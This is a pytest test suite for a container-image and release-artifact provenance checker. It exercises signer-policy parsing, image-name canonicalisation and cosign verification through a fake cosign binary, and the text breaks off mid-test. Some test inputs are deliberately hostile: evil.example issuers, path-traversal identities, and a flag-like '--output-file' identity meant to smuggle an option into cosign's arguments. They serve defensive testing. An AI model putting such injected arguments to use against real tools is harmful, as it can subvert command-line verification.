import email.message
import hashlib
import http.client
import http.server
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from collections import Counter
from datetime import UTC, date, datetime
from pathlib import Path
from types import SimpleNamespace

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))
import verify_pins  # noqa: E402
import verify_provenance  # noqa: E402
from verify_pins import Pin  # noqa: E402
from verify_provenance import CheckError, Signed, Unsigned  # noqa: E402

NODE = "0266f6c9d930c7e62881a56f737231ea23fc02b0e96703da0784a09032f71389"
ARBITRARY = "5d41402abc4b2a76b9719d911017c592ae2b6fd5f6e7c0b5a1f3e9d8c7b6a594"
SRI_BODY = "tvSh6bLvEbd97APD31AnojOrRC3AmcRj5R8sF8QIQitu3x2ucOb1kKmTkGDw41kjva+CGJfpkt+wYouk6yv56Q=="
ACTIONS = "https://token.actions.githubusercontent.com"
GOOGLE = "https://accounts.google.com"
GATEWAY = "ghcr.io/agentgateway/agentgateway"
PYTHON_IMAGE = "docker.io/library/python"
JAEGER = '"docker.io/jaegertracing/jaeger"'
GATEWAY_IDENTITY = "https://github.com/agentgateway/agentgateway/.github/workflows/release.yml@refs/tags/{tag}"
REPOSITORY_IMAGES = {
    "python",
    "node",
    "docker.gitea.com/gitea-mcp-server",
    "gitea/gitea",
    "ghcr.io/agentgateway/agentgateway",
    "ghcr.io/github/github-mcp-server",
    "jaegertracing/jaeger",
    "docker.io/library/busybox",
    "registry.k8s.io/pause",
}


CLAUDE_PACKAGES = {
    "@anthropic-ai/claude-code",
    *(
        f"@anthropic-ai/claude-code-{platform}"
        for platform in (
            "darwin-arm64",
            "darwin-x64",
            "linux-arm64",
            "linux-arm64-musl",
            "linux-x64",
            "linux-x64-musl",
            "win32-arm64",
            "win32-x64",
        )
    ),
}
KUBECTL = "https://dl.k8s.io/release/v1.37.3/bin/linux/amd64/kubectl"
GATEWAY_RELEASES = "github.com/agentgateway/agentgateway/releases/download"
TRIVY_RELEASES = "github.com/aquasecurity/trivy/releases/download"


def later():
    return time.monotonic() + 3600


def test_the_repository_policy_loads():
    policy = verify_provenance.base_policy()
    signed = {key: entry for key, entry in policy.items() if isinstance(entry, Signed)}
    assert signed == {
        ("image", GATEWAY): Signed(ACTIONS, GATEWAY_IDENTITY, None),
        ("image", "ghcr.io/github/github-mcp-server"): Signed(
            ACTIONS,
            "https://github.com/github/github-mcp-server/.github/workflows/docker-publish.yml@refs/tags/{tag}",
            None,
        ),
        ("image", "registry.k8s.io/pause"): Signed(GOOGLE, "krel-trust@k8s-releng-prod.iam.gserviceaccount.com", None),
        ("blob", "dl.k8s.io/release"): Signed(
            GOOGLE, "krel-staging@k8s-releng-prod.iam.gserviceaccount.com", "sig-cert"
        ),
        ("blob", "github.com/aquasecurity/trivy/releases/download"): Signed(
            ACTIONS,
            "https://github.com/aquasecurity/trivy/.github/workflows/reusable-release.yaml@refs/tags/{tag}",
            "bundle",
        ),
        ("blob", "github.com/sigstore/cosign/releases/download"): Signed(
            GOOGLE, "keyless@projectsigstore.iam.gserviceaccount.com", "bundle"
        ),
    }
    assert {key for key, entry in policy.items() if entry == Unsigned()} == {
        *(
            ("image", name)
            for name in (
                "docker.io/library/python",
                "docker.io/library/node",
                "docker.io/gitea/gitea",
                "docker.gitea.com/gitea-mcp-server",
                "docker.io/jaegertracing/jaeger",
                "docker.io/library/busybox",
            )
        ),
        ("blob", "github.com/agentgateway/agentgateway/releases/download"),
        *(("npm", name) for name in CLAUDE_PACKAGES),
    }


ISSUERS = f"issuer must be one of {ACTIONS}, {GOOGLE}"
IDENTITY_FORMS = "identity must be a GitHub workflow URI ending @refs/tags/{tag} or an email-form identity"
SIGNED_IMAGE = f'[image."{GATEWAY}"]\nissuer = "{ACTIONS}"\nidentity = "{GATEWAY_IDENTITY}"\n'
SIGNED_BLOB = (
    f'[blob."dl.k8s.io/release"]\nissuer = "{GOOGLE}"\nidentity = "krel-staging@x.example"\nsignature = "sig-cert"\n'
)


def test_a_policy_with_signed_and_unsigned_entries_parses():
    text = SIGNED_IMAGE + SIGNED_BLOB + '[unsigned]\nimage = ["docker.io/library/python"]\nnpm = ["left-pad"]\n'
    assert verify_provenance.parse_policy(text, "test.toml") == {
        ("image", GATEWAY): Signed(ACTIONS, GATEWAY_IDENTITY, None),
        ("blob", "dl.k8s.io/release"): Signed(GOOGLE, "krel-staging@x.example", "sig-cert"),
        ("image", PYTHON_IMAGE): Unsigned(),
        ("npm", "left-pad"): Unsigned(),
    }


@pytest.mark.parametrize(
    ("text", "reason"),
    [
        ('[images."python"]\nissuer = "https://a"\nidentity = "b"\n', "unknown table images"),
        (SIGNED_IMAGE + 'subject = "x"\n', f"image {GATEWAY}: needs exactly issuer, identity"),
        (f'[image."{GATEWAY}"]\nidentity = "x"\n', f"image {GATEWAY}: needs exactly issuer, identity"),
        ('[npm."left-pad"]\nissuer = "https://a"\nidentity = "b"\n', "unknown table npm"),
        (
            '[blob."dl.k8s.io/release"]\nissuer = "https://a"\nidentity = "b"\n',
            "needs exactly issuer, identity, signature",
        ),
        (SIGNED_IMAGE + 'signature = "bundle"\n', f"image {GATEWAY}: needs exactly issuer, identity"),
        (SIGNED_BLOB.replace("sig-cert", "pgp"), "signature must be one of sig-cert, bundle"),
        (SIGNED_IMAGE.replace("{tag}", "{version}"), IDENTITY_FORMS),
        (SIGNED_IMAGE.replace(ACTIONS, "http://issuer"), ISSUERS),
        (SIGNED_IMAGE.replace(ACTIONS, ""), "issuer must be a non-empty string"),
        (SIGNED_IMAGE + f'[unsigned]\nimage = ["{GATEWAY}"]\n', f"image {GATEWAY}: is both signed and unsigned"),
        ('[unsigned]\nimage = ["python", "python"]\n', "unsigned image: names must be unique non-empty strings"),
        ('[unsigned]\nimage = [""]\n', "unsigned image: names must be unique non-empty strings"),
        ('[unsigned]\naction = ["x"]\n', "unsigned: unknown kind action"),
        ('[unsigned]\nimage = "python"\n', "unsigned image: names must be unique non-empty strings"),
        (f"# python:3@sha256:{NODE}\n", "must not hold an @sha256: digest"),
        ("[unsigned\n", "Expected ']'"),
    ],
)
def test_a_policy_is_refused_with_a_reason_that_names_its_source(text, reason):
    with pytest.raises(CheckError) as caught:
        verify_provenance.parse_policy(text, "test.toml")
    assert str(caught.value).startswith("test.toml: ")
    assert reason in str(caught.value)


@pytest.mark.parametrize(
    ("issuer", "identity", "reason"),
    [
        ("https://evil.example", GATEWAY_IDENTITY, ISSUERS),
        ("https://token.actions.githubusercontent.com/", GATEWAY_IDENTITY, ISSUERS),
        (ACTIONS, GATEWAY_IDENTITY.replace("tags", "heads"), IDENTITY_FORMS),
        (ACTIONS, GATEWAY_IDENTITY.replace("{tag}", "v1.8.1"), IDENTITY_FORMS),
        (ACTIONS, GATEWAY_IDENTITY + "x", IDENTITY_FORMS),
        (ACTIONS, GATEWAY_IDENTITY.replace("https://", "http://"), IDENTITY_FORMS),
        (ACTIONS, GATEWAY_IDENTITY.replace("github.com", "evil.example"), IDENTITY_FORMS),
        (ACTIONS, GATEWAY_IDENTITY.replace("/.github/workflows/", "/"), IDENTITY_FORMS),
        (ACTIONS, "https://github.com/agentgateway/.github/workflows/release.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, ".*", IDENTITY_FORMS),
        (GOOGLE, "krel@k8s.example@x.example", IDENTITY_FORMS),
        (GOOGLE, "krel staging@x.example", IDENTITY_FORMS),
        (GOOGLE, "{tag}@x.example", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/../../.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/./x/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a/./.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a/../.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/-a/b/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a-/b/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a--b/c/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a_b/c/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a.b/c/.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (ACTIONS, f"https://github.com/{'a' * 40}/c/.github/workflows/r.yml@refs/tags/{{tag}}", IDENTITY_FORMS),
        (ACTIONS, f"https://github.com/a/{'c' * 101}/.github/workflows/r.yml@refs/tags/{{tag}}", IDENTITY_FORMS),
        (ACTIONS, "https://github.com/a/.../.github/workflows/r.yml@refs/tags/{tag}", IDENTITY_FORMS),
        (GOOGLE, "a@b", IDENTITY_FORMS),
        (GOOGLE, "@", IDENTITY_FORMS),
        (GOOGLE, "x@-", IDENTITY_FORMS),
        (GOOGLE, "x@.example.com", IDENTITY_FORMS),
        (GOOGLE, "x@example.com.", IDENTITY_FORMS),
        (GOOGLE, "x@example..com", IDENTITY_FORMS),
        (GOOGLE, "x@-example.com", IDENTITY_FORMS),
        (GOOGLE, "x@example-.com", IDENTITY_FORMS),
    ],
)
def test_a_signer_must_name_an_allowed_issuer_and_a_workflow_or_email_identity(issuer, identity, reason):
    text = f'[image."{GATEWAY}"]\nissuer = "{issuer}"\nidentity = "{identity}"\n'
    with pytest.raises(CheckError) as caught:
        verify_provenance.parse_policy(text, "test.toml")
    assert str(caught.value) == f"test.toml: image {GATEWAY}: {reason}"


@pytest.mark.parametrize(
    ("issuer", "identity"),
    [
        (ACTIONS, "https://github.com/a-b/c.d_e-f/.github/workflows/r.yaml@refs/tags/{tag}"),
        (ACTIONS, "https://github.com/a/.x/.github/workflows/r.yml@refs/tags/{tag}"),
        (ACTIONS, f"https://github.com/{'a-' * 19}a/{'c' * 100}/.github/workflows/r.yml@refs/tags/{{tag}}"),
        (GOOGLE, "krel-staging+x@k8s-releng-prod.iam.gserviceaccount.com"),
    ],
)
def test_a_signer_identity_in_github_and_dns_grammar_is_accepted(issuer, identity):
    text = f'[image."{GATEWAY}"]\nissuer = "{issuer}"\nidentity = "{identity}"\n'
    assert verify_provenance.parse_policy(text, "test.toml")[("image", GATEWAY)].identity == identity


@pytest.mark.parametrize(
    "line",
    [
        "curl - -o t https://x.example/v1.0/t",
        "curl - https://x.example/v1.0/t",
        "curl -o t - https://x.example/v1.0/t",
    ],
)
def test_a_curl_word_that_is_a_bare_dash_is_not_a_flag(line):
    assert verify_provenance.curl_fetch(line) is None


@pytest.mark.parametrize(
    ("line", "fetch"),
    [
        ("curl -fsSL -o t https://x.example/v1.0/t", ("t", "https://x.example/v1.0/t")),
        ("curl -fsSLo t https://x.example/v1.0/t", ("t", "https://x.example/v1.0/t")),
        ("curl -o t https://x.example/v1.0/t", ("t", "https://x.example/v1.0/t")),
    ],
)
def test_curl_short_flags_with_at_least_one_letter_are_read(line, fetch):
    assert verify_provenance.curl_fetch(line) == fetch


def test_every_signer_in_the_policy_names_an_allowed_issuer_and_identity_form():
    signed = [entry for entry in verify_provenance.base_policy().values() if isinstance(entry, Signed)]
    assert {entry.issuer for entry in signed} == {ACTIONS, GOOGLE}
    assert len(signed) == 6


@pytest.mark.parametrize(
    ("written", "canonical"),
    [
        ("python", PYTHON_IMAGE),
        ("docker.io/python", PYTHON_IMAGE),
        ("index.docker.io/library/python", PYTHON_IMAGE),
        ("registry-1.docker.io/python", PYTHON_IMAGE),
        ("Docker.IO/library/python", PYTHON_IMAGE),
        ("gitea/gitea", "docker.io/gitea/gitea"),
        ("ghcr.IO/agentgateway/agentgateway", GATEWAY),
        ("localhost/tool", "localhost/tool"),
        ("registry.k8s.io/pause", "registry.k8s.io/pause"),
    ],
)
def test_an_image_name_is_looked_up_under_one_spelling(written, canonical):
    assert verify_provenance.key(Pin("image", written, "1", NODE)) == ("image", canonical)


BAD_IMAGE_NAMES = [
    "ghcr.io./x/y",
    "ghcr.io:443/x/y",
    "localhost:5000/x",
    "ghcr.io/X/Y",
    "ghcr.io/x/Y",
    "docker.io/Library/python",
    "Python",
    "LOCALHOST/x",
    "xn--ghcr-.io/x",
    "-ghcr.io/x",
    "ghcr..io/x",
    "ghcr.io/x//y",
    "ghcr.io/x/y.",
    "user@ghcr.io/x",
]


@pytest.mark.parametrize("name", BAD_IMAGE_NAMES)
def test_an_image_name_with_a_port_trailing_dot_or_uppercase_path_is_refused(name):
    with pytest.raises(CheckError) as caught:
        verify_provenance.canonical_image(name)
    assert str(caught.value) == f"image {name}: {verify_provenance.BAD_IMAGE_NAME}"


@pytest.mark.parametrize("name", BAD_IMAGE_NAMES)
def test_a_policy_image_name_that_cannot_be_read_is_refused(name):
    with pytest.raises(CheckError) as caught:
        verify_provenance.parse_policy(f'[unsigned]\nimage = ["{name}"]\n', "test.toml")
    assert str(caught.value) == f"test.toml: image {name}: {verify_provenance.BAD_IMAGE_NAME}"


def items_repository(tmp_path, files):
    repo = tmp_path / "items"
    repo.mkdir()
    git(repo, "init", "--quiet")
    commit(repo, files)
    return verify_provenance.items_at(repo, "HEAD", later())


@pytest.mark.parametrize("name", ["ghcr.io./x/y", "ghcr.io/X/y", "ghcr.io/x/y.", "docker.io/Library/python"])
def test_a_pinned_image_whose_name_cannot_be_read_is_an_error(tmp_path, name):
    found, errors = items_repository(tmp_path, {"Dockerfile": f"FROM {name}:1@sha256:{NODE}\n"})
    assert found == Counter()
    assert errors == [f"Dockerfile: {name}:1@sha256:{NODE}: {verify_provenance.BAD_IMAGE_NAME}"]


@pytest.mark.parametrize(
    "line",
    [
        f"FROM python:3@sha256:{NODE.upper()}",
        f"FROM python:3@sha256:{NODE[:-1]}A",
        f"FROM python:3@SHA256:{NODE}",
        f"FROM python:3@Sha256:{NODE}",
        f"FROM python:3@sha256:{NODE} AS a\nFROM busybox:1@sha256:{NODE.upper()}",
    ],
)
def test_an_image_digest_not_in_lowercase_is_an_error(tmp_path, line):
    _, errors = items_repository(tmp_path, {"Dockerfile": f"{line}\n"})
    bad = line.splitlines()[-1]
    assert errors == [f"Dockerfile: an image digest must be written @sha256: with lowercase hex: {bad}"], errors


@pytest.mark.parametrize(
    ("written", "canonical"),
    [
        ("python", PYTHON_IMAGE),
        ("index.docker.io/library/python", PYTHON_IMAGE),
        ("docker.io/python", PYTHON_IMAGE),
        ("ghcr.IO/agentgateway/agentgateway", GATEWAY),
    ],
)
@pytest.mark.parametrize(
    "template",
    [
        f'[image."{{name}}"]\nissuer = "{ACTIONS}"\nidentity = "{GATEWAY_IDENTITY}"\n',
        '[unsigned]\nimage = ["{name}"]\n',
    ],
)
def test_a_policy_image_name_not_in_its_one_spelling_is_refused(written, canonical, template):
    with pytest.raises(CheckError) as caught:
        verify_provenance.parse_policy(template.replace("{name}", written), "test.toml")
    assert str(caught.value) == f"test.toml: image {written}: write it as {canonical}"


def test_every_image_pinned_in_the_repository_has_a_policy_entry():
    found = Counter({entry: count for entry, count in verify_pins.pins_at(ROOT, "HEAD", later())[0].items()})
    images = Counter({(path, pin): count for (path, pin), count in found.items() if pin.kind == "image"})
    assert {pin.name for _, pin in images} == REPOSITORY_IMAGES
    assert verify_provenance.coverage_errors(images, verify_provenance.base_policy()) == []


def test_an_item_without_an_entry_is_named_once_with_its_first_path():
    pin = Pin("image", "evil/image", "1", NODE)
    found = Counter(
        {("b/compose.yaml", pin): 1, ("a/Dockerfile", pin): 2, ("a/Dockerfile", Pin("image", "python", "3", NODE)): 1}
    )
    policy = {("image", PYTHON_IMAGE): Unsigned()}
    assert verify_provenance.coverage_errors(found, policy) == [
        f"a/Dockerfile: {pin}: no entry in .github/upstream-signers.toml"
    ]


def test_the_checker_passes_the_python_image_scan_that_covers_it():
    path = "scripts/verify_provenance.py"
    assert verify_pins.python_errors(path, (ROOT / path).read_text()) == []


PAUSE = '[image."registry.k8s.io/pause"]\nissuer = "https://accounts.google.com"\nidentity = "krel-trust@k8s.example"\n'
BUSYBOX = '"docker.io/library/busybox"'
UNSIGNED = f'[unsigned]\nimage = ["{PYTHON_IMAGE}", {BUSYBOX}]\n'
POLICY_TEXT = SIGNED_IMAGE + PAUSE + UNSIGNED
GATEWAY_PIN = f"{GATEWAY}:v1.8.1@sha256:{NODE}"
GATEWAY_V181 = GATEWAY_IDENTITY.replace("{tag}", "v1.8.1")
FAKE_COSIGN = """#!{python}
import json
import os
import re
import sys
import time

arguments = sys.argv[1:]
start = time.time()
text = " ".join(arguments)
if any(part in text for part in {sleeps!r}):
    time.sleep(30)
time.sleep({hold!r})
with open({log!r}, "a") as log:
    log.write(json.dumps({{"argv": arguments, "env": sorted(os.environ), "start": start, "end": time.time()}}) + "\\n")
sys.stderr.write({stderr!r})
sys.exit(next((code for part, code in {codes!r}.items() if part in text), 0))
"""


def git(repo, *args):
    return subprocess.run(
        ["git", "-C", str(repo), "-c", "user.name=test", "-c", "user.email=test@example.com", *args],
        env={"PATH": os.environ["PATH"], "HOME": str(repo), "GIT_CONFIG_NOSYSTEM": "1"},
        capture_output=True,
        check=True,
        timeout=30,
    )


def commit(repo, files):
    for path, text in files.items():
        if text is None:
            git(repo, "rm", "--quiet", path)
            continue
        (repo / path).parent.mkdir(parents=True, exist_ok=True)
        (repo / path).write_text(text)
    git(repo, "add", "--all")
    git(repo, "commit", "--quiet", "--no-gpg-sign", "--allow-empty", "--message", "change")


@pytest.fixture
def trusted(tmp_path, monkeypatch):
    root = tmp_path / "trusted"
    (root / ".github").mkdir(parents=True)
    (root / verify_provenance.POLICY).write_text(POLICY_TEXT)
    monkeypatch.setattr(verify_provenance, "ROOT", root)
    return root / verify_provenance.POLICY


@pytest.fixture
def repository(tmp_path, trusted):
    repo = tmp_path / "repo"
    repo.mkdir()
    git(repo, "init", "--quiet", "--initial-branch", "main")
    commit(
        repo,
        {
            "Dockerfile": f"FROM python:3.13.18-slim@sha256:{NODE}\n",
            "compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY_PIN}\n",
            verify_provenance.POLICY: POLICY_TEXT,
            "README": "pins\n",
        },
    )
    return repo


@pytest.fixture
def cosign(tmp_path, monkeypatch):
    folder = tmp_path / "bin"
    folder.mkdir()
    log = tmp_path / "cosign.log"
    monkeypatch.setenv("PATH", f"{folder}{os.pathsep}{os.environ['PATH']}")

    def install(codes=None, stderr="", sleeps=(), hold=0.0):
        path = folder / "cosign"
        path.write_text(
            FAKE_COSIGN.format(
                python=sys.executable, log=str(log), codes=codes or {}, stderr=stderr, sleeps=sleeps, hold=hold
            )
        )
        path.chmod(0o755)

    def calls():
        return [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []

    install()
    return SimpleNamespace(install=install, calls=calls, argv=lambda: [call["argv"] for call in calls()])


def pull_request(repo):
    return verify_provenance.verify(repo, "pr", "HEAD^1", 0)


def verify_argv(identity, issuer, reference):
    return ["verify", f"--certificate-identity={identity}", f"--certificate-oidc-issuer={issuer}", "--", reference]


def probe_argv(reference):
    return ["verify", "--certificate-identity-regexp=.*", "--certificate-oidc-issuer-regexp=.*", "--", reference]


def test_a_changed_signed_image_is_verified_by_digest_against_the_identity_for_its_tag(repository, cosign):
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == []
    assert cosign.argv() == [verify_argv(GATEWAY_V181, ACTIONS, f"{GATEWAY}@sha256:{ARBITRARY}")]


def test_a_literal_identity_is_passed_unchanged(repository, cosign):
    commit(repository, {"kubernetes.py": f'PAUSE = "registry.k8s.io/pause:3.10@sha256:{NODE}"\n'})
    assert pull_request(repository) == []
    assert cosign.argv() == [verify_argv("krel-trust@k8s.example", GOOGLE, f"registry.k8s.io/pause@sha256:{NODE}")]


def test_a_head_identity_that_looks_like_a_flag_stays_inside_its_flag_value(repository, cosign):
    signed_python = f'[image."{PYTHON_IMAGE}"]\nissuer = "{ACTIONS}"\nidentity = "--output-file@x.example"\n'
    commit(
        repository,
        {verify_provenance.POLICY: SIGNED_IMAGE + PAUSE + signed_python + UNSIGNED.replace(f'"{PYTHON_IMAGE}", ', "")},
    )
    assert pull_request(repository) == []
    assert cosign.argv() == [verify_argv("--output-file@x.example", ACTIONS, f"python@sha256:{NODE}")]


def test_cosign_sees_only_path_and_home(repository, cosign, monkeypatch):
    for name in ("GH_TOKEN", "COSIGN_REPOSITORY", "SIGSTORE_ROOT_FILE", "TUF_ROOT", "COSIGN_EXPERIMENTAL"):
        monkeypatch.setenv(name, "set")
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == []
    [call] = cosign.calls()
    assert {"PATH", "HOME"} <= set(call["env"])
    assert not {"GH_TOKEN", "COSIGN_REPOSITORY", "SIGSTORE_ROOT_FILE", "TUF_ROOT", "COSIGN_EXPERIMENTAL"} & set(
        call["env"]
    )


@pytest.mark.parametrize("code", [1, 12])
def test_a_failed_verify_names_the_identity_the_issuer_and_the_exit_code(repository, cosign, code):
    cosign.install({ARBITRARY: code}, stderr="x" * 600)
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == [
        f"{GATEWAY}:v1.8.1@sha256:{ARBITRARY}: no signature by {GATEWAY_V181} ({ACTIONS}): cosign exit {code}: "
        f"{'x' * 500}... (100 more characters)"
    ]


def test_no_signature_on_a_signed_entry_fails_and_allows_for_a_lookup_failure(repository, cosign):
    cosign.install({ARBITRARY: 10})
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == [
        f"{GATEWAY}:v1.8.1@sha256:{ARBITRARY}: no signature found by {GATEWAY_V181}, or the registry lookup failed;"
        " re-run before treating as unsigned (cosign exit 10)"
    ]


def test_missing_cosign_fails_only_when_a_check_needs_it(repository, cosign, monkeypatch):
    which = shutil.which
    monkeypatch.setattr(shutil, "which", lambda name, *args, **kwargs: None if name == "cosign" else which(name))
    commit(repository, {"README": "changed\n"})
    assert pull_request(repository) == []
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == ["cosign not on PATH"]
    assert cosign.calls() == []


def test_a_passed_deadline_fails_the_run(repository, cosign, monkeypatch):
    monkeypatch.setattr(verify_provenance, "LOOKUP_DEADLINE_SECONDS", 0)
    [problem] = pull_request(repository)
    assert problem.startswith("cannot finish the checks: TimeoutError: ")


def test_a_cosign_call_that_outlives_its_timeout_fails_the_run(repository, cosign, monkeypatch):
    monkeypatch.setattr(verify_pins, "TIMEOUT_SECONDS", 1)
    cosign.install(sleeps=[ARBITRARY])
    commit(repository, {"compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n"})
    [problem] = pull_request(repository)
    assert problem.startswith("cannot finish the checks: TimeoutExpired: ")


def test_unchanged_pins_under_an_unchanged_policy_make_no_cosign_call(repository, cosign):
    commit(repository, {"README": "changed\n"})
    assert pull_request(repository) == []
    assert cosign.calls() == []


SIGNER_CHANGES = [
    (GATEWAY_IDENTITY, GATEWAY_IDENTITY.replace("release.yml", "renamed.yml")),
    (
        f'issuer = "{ACTIONS}"\nidentity = "{GATEWAY_IDENTITY}"',
        f'issuer = "{GOOGLE}"\nidentity = "{GATEWAY_IDENTITY}"',
    ),
]
SIGNER_CHANGED = "a signed upstream cannot change its issuer or identity in a pull request; owner bypass"
FLIPPED = "a signed upstream cannot become unsigned in a pull request; owner bypass"
GATEWAY_UNSIGNED = PAUSE + UNSIGNED.replace(BUSYBOX, f'{BUSYBOX}, "{GATEWAY}"')


@pytest.mark.parametrize("change", SIGNER_CHANGES)
def test_a_changed_signer_in_head_is_refused_without_a_cosign_call(repository, cosign, change):
    commit(repository, {verify_provenance.POLICY: POLICY_TEXT.replace(*change)})
    assert pull_request(repository) == [f"{GATEWAY_PIN}: {SIGNER_CHANGED}"]
    assert cosign.calls() == []


@pytest.mark.parametrize(
    ("policy", "problem"),
    [
        (GATEWAY_UNSIGNED, FLIPPED),
        (POLICY_TEXT.replace(*SIGNER_CHANGES[0]), SIGNER_CHANGED),
        (POLICY_TEXT.replace(*SIGNER_CHANGES[1]), SIGNER_CHANGED),
    ],
)
def test_a_signed_entry_with_no_pin_cannot_be_loosened_in_a_pull_request(repository, cosign, policy, problem):
    commit(repository, {"compose.yaml": "services: {}\n"})
    commit(repository, {verify_provenance.POLICY: policy})
    assert pull_request(repository) == [f"image {GATEWAY}: {problem}"]
    assert cosign.calls() == []


def test_a_signed_entry_with_no_pin_can_be_removed_in_a_pull_request(repository, cosign):
    commit(repository, {"compose.yaml": "services: {}\n"})
    commit(repository, {verify_provenance.POLICY: PAUSE + UNSIGNED})
    assert pull_request(repository) == []


def test_an_unsigned_upstream_that_head_marks_signed_is_checked_against_the_head_identity(repository, cosign):
    signed_python = f'[image."{PYTHON_IMAGE}"]\nissuer = "{ACTIONS}"\nidentity = "python@x.example"\n'
    commit(
        repository,
        {verify_provenance.POLICY: SIGNED_IMAGE + PAUSE + signed_python + UNSIGNED.replace(f'"{PYTHON_IMAGE}", ', "")},
    )
    assert pull_request(repository) == []
    assert cosign.argv() == [verify_argv("python@x.example", ACTIONS, f"python@sha256:{NODE}")]


def test_a_signed_image_marked_unsigned_in_head_fails_without_a_probe(repository, cosign):
    cosign.install({ARBITRARY: 10})
    commit(
        repository,
        {
            verify_provenance.POLICY: GATEWAY_UNSIGNED,
            "compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n",
        },
    )
    assert pull_request(repository) == [f"{GATEWAY}:v1.8.1@sha256:{ARBITRARY}: {FLIPPED}"]
    assert cosign.calls() == []


def test_a_signed_image_marked_unsigned_under_another_spelling_in_head_fails(repository, cosign):
    alias = "ghcr.IO/agentgateway/agentgateway"
    cosign.install({ARBITRARY: 10})
    commit(
        repository,
        {
            verify_provenance.POLICY: POLICY_TEXT.replace(BUSYBOX, f'{BUSYBOX}, "{alias}"'),
            "other.yaml": f"services:\n  gateway:\n    image: {alias}:v1.8.1@sha256:{ARBITRARY}\n",
        },
    )
    assert pull_request(repository) == [f"HEAD:{verify_provenance.POLICY}: image {alias}: write it as {GATEWAY}"]
    assert cosign.calls() == []


def test_a_signed_image_pinned_under_another_spelling_is_checked_as_signed(repository, cosign):
    alias = "ghcr.IO/agentgateway/agentgateway"
    commit(repository, {"other.yaml": f"services:\n  gateway:\n    image: {alias}:v1.8.1@sha256:{NODE}\n"})
    assert pull_request(repository) == []
    assert cosign.argv() == [verify_argv(GATEWAY_V181, ACTIONS, f"{alias}@sha256:{NODE}")]


def test_a_head_pin_the_scan_cannot_read_fails(repository, cosign):
    commit(repository, {"other.yaml": f"services:\n  gateway:\n    image: GHCR.io/x/y:1@sha256:{ARBITRARY}\n"})
    problems = pull_request(repository)
    assert any("cannot check a digest without a name:tag" in problem for problem in problems), problems
    assert cosign.calls() == []


@pytest.mark.parametrize("inside", ["", "tools"])
def test_pr_mode_refuses_a_checker_run_from_the_pull_request_checkout(repository, cosign, monkeypatch, inside):
    cosign.install({ARBITRARY: 10})
    commit(
        repository,
        {
            verify_provenance.POLICY: PAUSE + UNSIGNED.replace(BUSYBOX, f'{BUSYBOX}, "{GATEWAY}"'),
            "compose.yaml": f"services:\n  gateway:\n    image: {GATEWAY}:v1.8.1@sha256:{ARBITRARY}\n",
        },
    )
    (repository / "tools").mkdir(exist_ok=True)
    monkeypatch.setattr(verify_provenance, "ROOT", repository / inside)
    assert pull_request(repository) == [
        "pr mode must run the checker and its signer policy from a checkout other than --root"
    ]
    assert cosign.calls() == []


@pytest.mark.parametrize(
    ("code", "problems"),
    [
        (10, []),
        (
            0,
            [
                f"python:3.14@sha256:{ARBITRARY}: upstream signs this digest;"
                f" record its signer in {verify_provenance.POLICY}"
            ],
        ),
        (1, [f"python:3.14@sha256:{ARBITRARY}: cannot tell whether upstream signs this digest: cosign exit 1: denied"]),
    ],
)
def test_a_changed_unsigned_image_is_probed_for_any_signature(repository, cosign, code, problems):
    cosign.install({ARBITRARY: code}, stderr="denied\n")
    commit(repository, {"Dockerfile": f"FROM python:3.14@sha256:{ARBITRARY}\n"})
    assert pull_request(repository) == problems
    assert cosign.argv() == [probe_argv(f"python@sha256:{ARBITRARY}")]


@pytest.mark.parametrize(
    ("code", "problems"),
    [
        (10, []),
        (
            0,
            [
                f"jaegertracing/jaeger:2.23.0@sha256:{ARBITRARY}: upstream signs this digest; record its signer in"
                f" {verify_provenance.POLICY}"
            ],
        ),
    ],
)
def test_a_new_image_whose_unsigned_entry_is_only_in_head_is_probed(repository, cosign, code, problems):
    cosign.install({ARBITRARY: code})
    commit(
        repository,
        {
            verify_provenance.POLICY: POLICY_TEXT.replace(BUSYBOX, f"{BUSYBOX}, {JAEGER}"),
            "jaeger.yaml": f"services:\n  jaeger:\n    image: jaegertracing/jaeger:2.23.0@sha256:{ARBITRARY}\n",
        },
    )
    assert pull_request(repository) == problems
    assert cosign.argv() == [probe_argv(f"jaegertracing/jaeger@sha256:{ARBITRARY}")]


def test_a_new_signed_upstream_only_in_head_needs_a_policy_first_pull_request(repository, cosign):
    mcp = f'[image."ghcr.io/github/github-mcp-server"]\nissuer = "{ACTIONS}"\nidentity = "mcp@x.example"\n'
    commit(
        repository,
        {
